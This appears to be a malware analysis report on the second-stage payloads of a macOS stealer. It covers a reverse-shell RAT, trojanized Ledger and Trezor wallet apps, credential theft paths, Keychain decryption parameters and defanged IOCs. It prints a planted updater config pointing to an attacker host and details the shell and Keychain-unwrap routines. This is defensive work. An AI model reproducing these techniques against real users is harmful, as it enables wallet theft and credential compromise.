## Stage-2 payloads: the agent and the trojanized wallets

After the Dezuboh stealer finishes its first-stage smash-and-grab, it pulls down three
distinct second-stage artifacts: a hidden RAT (`.agnt`) and two trojanized "hardware
wallet companion" apps (Ledger Live, Trezor Suite). All three were analyzed statically
in an isolated sandbox; nothing was executed. The agent binary was additionally driven
under Unicorn emulation only.

The three payloads share one unifying tell: **ad-hoc / signature-stripped code signing**.
None of them carries a real Apple Developer-ID signature or notarization ticket, which is
normally fatal on modern macOS — but the running stealer pre-clears the quarantine
attribute (`xattr -c`) and `ditto`-overwrites the genuine apps in place, so Gatekeeper
never gets a vote.

### The `.agnt` agent — a C2-tasked RAT from the same builder

`stage2/agnt.bin` is a 330,032-byte universal Mach-O (x86_64 + arm64, both PIE),
downloaded with `filename="agent"`. It is **ad-hoc signed** on both slices
(CodeDirectory `flags=0x2`, CD v0x20400/SHA-256, empty 8-byte CMS, no Team ID) — the only
"Apple" string in the signature blob is the entitlements-plist DOCTYPE, not a certificate.

It is not a stealer; it is a **remote-access backdoor** that reads a one-byte opcode and
dispatches against a vtable of task objects, throwing `std::runtime_error("invalid task
type")` (xref `0x1000050e6`) on unknown ops. It exhibits the same obfuscation posture as
the Dezuboh stealer — an almost-empty `__cstring` (only C++ runtime literals), no cleartext
URLs/IPs/paths, and all operational strings XOR-decoded onto the stack at runtime
(`movaps`/`xorps`). Its popen command buffers are assembled from runtime registers, i.e.
the commands arrive from the C2.

**Verified capabilities:**

- **Interactive TCP reverse shell (highest confidence).** The x86_64 function
  `0x1000042aa`–`0x100004506` contains the full canonical chain in source order:
  `getaddrinfo` → `socket(SOCK_STREAM, IPPROTO_TCP)` → `connect` → `fork` → `setsid` →
  `dup2(fd,0/1/2)` → `execve`, with `kill(pid,9)`/`wait4` teardown. The XOR-obfuscated
  `execve` immediates decode (independently reproduced) to
  `execve("/bin/zsh", {"/bin/zsh","-i"}, environ)` — a textbook interactive shell with
  stdin/stdout/stderr dup'd onto the connected socket. The arm64 slice has the identical
  syscall set. Host/port arrive as task data (consistent with the known C2
  `196.251.107[.]171:3000` / `fewfwfwfwfwf[.]info`).
- **Shell-command execution** via two `popen` sites (`0x1000019aa`, `0x10000373b`) whose
  command/mode buffers are XOR-assembled from runtime registers (C2-supplied).
- **Crypto clipper.** A clipboard read + overwrite primitive: `NSPasteboard`
  `generalPasteboard` → `stringForType:` (read) → `clearContents` + `setString:forType:`
  with `NSPasteboardTypeString` (overwrite), selrefs at `__DATA,__objc_selrefs`
  `0x100016340` — the classic swap-the-copied-wallet-address attack.

**Confirmed negatives:** no keylogging (no CGEventTap/IOHIDManager/NSEvent), no screen
capture (no CGDisplay/CGWindowList), no CommonCrypto. The agent does **not** install its
own persistence — the `com.hlpr.agent` LaunchAgent is dropped by the stealer, not the
agent.

**Same-builder attribution.** The agent's signing identifier is
`macos-agent-555549449eb8e9e655a0340a9c3ccc269e59dd6c` (both slices). Dezuboh's stealer
uses `macos-stealer-v2-555549447c37d273301e3c5f9cf8d1155034eb89`. Decomposed, both follow
the scheme `macos-<role>-` + `55554944` + `<own LC_UUID, dashes stripped>`. The shared
`55554944` prefix is literally the ASCII string **"UUID"** in hex
(`bytes.fromhex('55554944') == b'UUID'`), and the 32-hex suffix is each binary's own
arm64 LC_UUID. Combined with identical `minos 11.5 / sdk 26.0 / ld 1221.4` and identical
ad-hoc signing convention, this is strong evidence the agent and stealer are different
programs from the **same build pipeline / operator**.

**Note (impersonation):** the agent's entitlements impersonate Apple test infrastructure —
`temporary-exception.files.absolute-path.read-only = ["/"]` (read any file) plus
mach-lookup to `com.apple.testmanagerd` / `dt.testmanagerd.runner` / `coresymbolicationd`.

### The trojanized Ledger Live — a hijacked auto-update feed

`stage2/ledger-wallet.zip` is a **re-signed clone of genuine Ledger Live 2.133.0**, not a
JS-injected or binary-patched skimmer. The original Ledger SAS Developer-ID signature was
stripped and replaced with empty ad-hoc signatures on the main executable and helpers
(CodeDirectory `flags=0x2`, empty CMS, identifier `com.ledger.live`); no notarization
ticket is present. The app masquerades in Finder as "Ledger Wallet" while keeping the
bundle id `com.ledger.live`.

**The single injected component** is one 117-byte file:
`Ledger Wallet.app/Contents/Resources/app-update.yml`

```
provider: generic
url: hxxps://miov2iaiaoubqosiqoiajwowiwjso[.]online
updaterCacheDirName: ledger-live-desktop-updater
```

A legitimate Ledger Live points this `url` at `download.live.ledger.com`. Here it is
re-pointed to the MioLab-controlled host `miov2iaiaoubqosiqoiajwowiwjso[.]online` (note the
`mio` = MioLab prefix). The genuine, unmodified `main.bundle.js` (`Ssr` function) wires the
updater IPC and then runs `autoUpdater.autoInstallOnAppQuit = true; autoUpdater.autoDownload
= true; autoUpdater.checkForUpdates()` on launch — so the app silently downloads and
installs whatever second stage the operator serves through the hijacked feed. The malicious
`app-update.yml` is sealed into the bundle's re-signature: its bytes match the
`_CodeSignature/CodeResources` entry for `Resources/app-update.yml`, proving the attacker
modified the file and then ad-hoc re-signed the bundle. (Per the verifier: CodeResources v1
seals use **SHA-1**, value `+WVLPD0cPA+zgw56hXUzblNC4d8=`; the file's SHA-256 below is a
separate IOC.)

**Confirmed negatives:** the `app.asar` is byte-for-byte genuine Ledger Live code (full
SHA-1 matches its CodeResources seal `etVcj3Vtjoa3HRBrPiQQ7kxHOrg=`) — no injected
seed/mnemonic/private-key capture, no injected fetch/XHR/eval/base64 payload, and **zero**
Dezuboh C2 IOCs in any JS (`196.251.107[.]171`, `fewfwfwfwfwf[.]info`, `/api/reports`,
`user_id=134`, the updater host, `navigator.clipboard.readText` — none present). The four
dylibs are all stock Electron; no foreign dylib, LaunchAgent, or `DYLD_INSERT_LIBRARIES`.
`NSAllowsArbitraryLoads=true` permits the cleartext-friendly updater. **Seed-phrase theft is
delegated to whatever the operator pushes through the hijacked update channel — it is not
present in this captured bundle.**

### The trojanized Trezor Suite — substitution, not injection

`stage2/trezor-suite.zip` is a single `Trezor Suite.app` (874 zip entries, standard
Electron layout). What makes it malicious is the **substitution itself**, not any injected
code:

- **Unsigned.** All 874 members contain **zero `_CodeSignature`/`CodeResources` entries**.
  The main executable `Contents/MacOS/Trezor Suite` is single-arch x86_64 (Mach-O magic
  `cffaedfe`, i.e. `MH_MAGIC_64`, **not** the `cafebabe` fat magic) with **no
  `LC_CODE_SIGNATURE`**. A genuine Trezor Suite is a *universal* (arm64+x86_64),
  Developer-ID-signed, SatoshiLabs-notarized app.
- **`.dev` variant.** Info.plist `CFBundleIdentifier = io.trezor.TrezorSuite.dev`
  (genuine release = `io.trezor.TrezorSuite`); asar package is `@trezor/suite-desktop-dev`
  v26.3.3.
- **asar integrity mismatch.** Declared `ElectronAsarIntegrity` SHA-256 (`4c951c21…aef357`)
  does not match the actual 69 MB `app.asar` (`05ca2570…8802b`) — would fail under
  integrity enforcement.
- **Build-environment tell.** ~28 firmware `.bin` images and `bin/tor/tor` are 130–132-byte
  **Git LFS pointer stubs** (`version https://git-lfs.github.com/spec/v1` / `oid sha256:…`
  / `size N`), proving the attacker rebuilt the app from a source checkout without
  `git lfs pull`, on an Intel box, lacking the SatoshiLabs signing identity, then
  Electron-packaged it unsigned.

**Verifier corrections to the original analysis (flagged):**
- "Every one of the 19 Mach-O has no `LC_CODE_SIGNATURE`" is **wrong** — 2 are signed:
  `bin/coinjoin/WalletWasabi.WabiSabiClientLibrary` carries an upstream **vendor**
  signature (Team ID `C3P22XVH2C` = zkSNACKs/Wasabi), and the `usb` prebuild's arm64 slice
  has an ad-hoc signature. These are pre-signed third-party prebuilts copied in verbatim
  and do not legitimize the app. Correct statement: **17/19 unsigned**; the load-bearing
  absence is the outer SatoshiLabs Developer-ID signature + notarization.
- "x86_64-only" is imprecise — the repacked Electron app/helpers/framework are x86_64-only,
  but the vendored `usb` prebuild is genuinely universal.

**Confirmed negatives:** raw-byte IOC scan across the full 69 MB asar (3,703 entries) and
all 19 Mach-O for the Dezuboh C2/build IOCs → **0 hits**. `dist/app.js` is clean (its
exec/eval uses are legitimate: `scutil --get ComputerName`, Squirrel auto-updater, a
protobuf.js shim). All external hosts are legitimate `*.trezor.io`/blockbook/stellar/github.
No foreign npm package, dylib, LaunchAgent, `DYLD_INSERT_LIBRARIES`, or postinstall script.
The only `killall`/`ditto` string hits are false positives (a zxcvbn password wordlist and
the `application/vnd.eclipse.ditto+json` mime-db entry). **The Trezor app code is verbatim-
clean; the trojanization is the drop-in unsigned replacement that becomes a trusted launch
surface for the `.agnt` stage or future operator-served tampered builds.**

### Data-collection paths & the 3DES routine

The stealer's collection paths are pure in-process C++ `std::filesystem` recursive copy +
`ofstream`, with all path literals XOR-decrypted at runtime (invisible to `strings`).
Recovered via Unicorn emulation (a synthetic in-memory FS driver + libc++ ABI hooks): 35
directories walked, 22 file open/read targets.

**Theft targets (observed, decrypted strings):**
- **Chromium browsers** (recursive copy of Login Data / Cookies / Web Data / Local State /
  IndexedDB / Local Storage leveldb): Chrome (+Beta/Canary/Dev/for Testing), Brave, Arc,
  Chromium, CocCoc, Edge, Opera, OperaGX, Vivaldi, Yandex.
- **Gecko browsers** (key4.db / logins.json / cookies.sqlite / cert9.db): Firefox,
  LibreWolf, SeaMonkey, Tor Browser, Waterfox, Zen.
- **Browser wallet extensions** (Chromium `Local Extension Settings/<id>`): MetaMask
  `nkbihfbeogaeaoehlefnkodbefgpgknn`, Binance `fhboh…`, Coinbase Wallet `hnfank…`,
  Phantom `bfnael…`, Trust `egjidj…`.
- **Desktop wallets / apps:** Exodus, Electrum (`Electrum/wallets`), Coinbase, and
  **`Telegram Desktop/tdata`** (session theft).
- **Apple Keychain:** `~/Library/Keychains/login.keychain-db` (parsed in-process; the
  `kych` magic is XOR-built at runtime).
- **Apple Notes:** `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`.
- **Local hidden keystore:** `~/.hlpr/.ownrid`, `~/.hlpr/.pass`,
  `~/.hlpr/.keys/<Browser> Safe Storage.txt`; staged to `/tmp/<id>/…` (incl.
  `Browsers/Chromium/Safe Storage/<Browser> Safe Storage.txt`) before the known curl exfil.

**The 3DES routine — the Keychain unwrap, not config crypto.** `CCCrypt` could not be
reached dynamically (it sits behind the keychain-blob parser, which throws on the stubbed
empty `fread`; forging a valid keychain DB was out of scope). But the parameters are
hard-coded immediates at the call sites and are unambiguous:

```
CCKeyDerivationPBKDF(alg=2 PBKDF2, prf=1 HMAC-SHA1, rounds=1000,
                     saltLen=20, keyLen=24)            -> 24-byte key
CCCrypt(op=1 decrypt, alg=2 3DES, options=1 PKCS7->CBC,
        keyLen=24)                                     -> output length-checked == 44
```

This is the **Apple macOS Keychain DB-key unwrap algorithm** — an offline
`login.keychain-db` decryptor. Using the login password captured via the fake password
dialog + `dscl . -authonly` loop (saved to `~/.hlpr/.pass`), it decrypts the Keychain
in-process — specifically the per-browser **"<Browser> Safe Storage"** AES keys, which are
in turn used to decrypt Chromium saved passwords/cookies. It is **not** generic config
crypto. No new popen/system commands appear on this path beyond the already-known set.

### Config feature flags

The build config carries an 8-byte flag array (parsed in
`build_info_t` constructor `0x10003fcdc`, stored at object offsets +200..+207). In `main`
the object base is `rbp-18136`, so `flag[i] = rbp-(17936-i)`. Gated feature blocks build
XOR-encrypted command strings on the stack and `vpxor` them against a fixed 16-byte key set
once at `0x10000363c` (dwords `[4042068353, 1556858394, 3561611895, 718884840]`); that key
decoded every gated string cleanly, confirming each mapping.

For the analyzed build, the flag array is `01 01 01 00 01 01 00 00`:

| flag | val | feature | confidence |
|---|---|---|---|
| flag[0] | 1 ON | Document filegrabber (pdf/txt/rtf); reads field1 (size cap) next | HIGH |
| flag[1] | 1 ON | Ledger Live wallet hijack (`Ledger Live`, `ledger-wallet`, `&arch=`, `x86_64`) | HIGH |
| flag[2] | 1 ON | Trezor Suite wallet hijack (`Trezor Suite`, `.zip`, `/api/download/`, `xattr -c`) | HIGH |
| flag[3] | 0 OFF | Apple Notes + Safari grabber (disabled this build) | HIGH |
| flag[4] | 1 | sub-parameter for grabber/wallet command builders (no gate; raw byte copied into cmd structs) | MEDIUM (semantic unconfirmed) |
| flag[5] | 1 ON | Fake macOS password `display dialog` | HIGH |
| flag[6] | 0 | password-dialog behavior parameter (no gate; read into a display-dialog arg) | MEDIUM (semantic unconfirmed) |
| flag[7] | 0 | reserved/unused (zero references) | HIGH |

`field1 = 256` (read at `0x10002050c`, inside the flag[0] block) is the **filegrabber max
collection size in MiB** — passed as `256*1024*1024` (the `maxFilesSize`/`bankSize` cap in
the filegrabber AppleScript).

**Important caveat:** Do-Not-Disturb / NotificationCenter suppression, the `.agnt` download
+ `com.hlpr.agent` LaunchAgent persistence, and the curl exfil to `/api/reports/upload` are
**not gated by any trailing flag** — there are no `cmpb`/`testb` guards on `-179xx` for them.
In this build these capabilities run **unconditionally**, regardless of operator flag
settings. Only six offsets are used as gates (flags 0,1,2,3,5), two as parameters (4,6),
and flag 7 is dead.

### Indicators of compromise (IOCs)

**Hashes (SHA-256):**
- `.agnt` agent (`stage2/agnt.bin`): `4e2c0396e96e3e5d763fdcba313ace876ca45333c7683a087698768ff2ea277f`
- Trojan Ledger main exe (`Ledger Wallet.app/Contents/MacOS/Ledger Wallet`): `d067af16f5c101025913410c48b5327b37e8aa236903f6b52122c164930a3cc5`
- Planted `app-update.yml`: `c383789cf9809290ae2a194ed44176e4fc36fbceb0260958e481a8562b0f16c9` (SHA-1 seal `+WVLPD0cPA+zgw56hXUzblNC4d8=`)
- Trojan Trezor main exe (`Trezor Suite.app/Contents/MacOS/Trezor Suite`): `b31e8970defc59fa7327d08db24b82e494a6fc5a2dca9054919f0505faef7d6a`

**Signing identifiers (all ad-hoc, CodeDirectory `flags=0x2`, empty CMS):**
- Agent: `macos-agent-555549449eb8e9e655a0340a9c3ccc269e59dd6c`
- Stealer (Dezuboh): `macos-stealer-v2-555549447c37d273301e3c5f9cf8d1155034eb89`
- Builder scheme: `macos-<role>-` + `55554944` (hex of ASCII "UUID") + `<own LC_UUID nodash>`
- Trojan Ledger: `com.ledger.live` (ad-hoc, masquerading bundle named "Ledger Wallet")
- Trojan Trezor: `io.trezor.TrezorSuite.dev`, unsigned, asar integrity declared `4c951c21…aef357` vs actual `05ca2570…8802b`

**Hosts / endpoints:**
- C2 / operator panel: `hxxp://196.251.107[.]171:3000`, `hxxps://fewfwfwfwfwf[.]info`
- Hijacked Ledger updater feed (new): `hxxps://miov2iaiaoubqosiqoiajwowiwjso[.]online`
- Exfil endpoint: `POST /api/reports/upload` (fields `user_id=134`, `build_tag=Dezuboh`)
- Wallet-trojan download endpoint: `/api/download/`

**On-host artifacts:**
- LaunchAgent persistence label: `com.hlpr.agent` (installed by the stealer)
- Hidden directory: `~/.hlpr/` — `.ownrid`, `.pass` (captured login password), `.keys/<Browser> Safe Storage.txt`
- Staging directory: `/tmp/<id>/…`
- Trojanized apps dropped into `/Applications/` (`Ledger Live` / `Trezor Suite`) after killing the genuine signed apps and clearing quarantine (`xattr -c`)
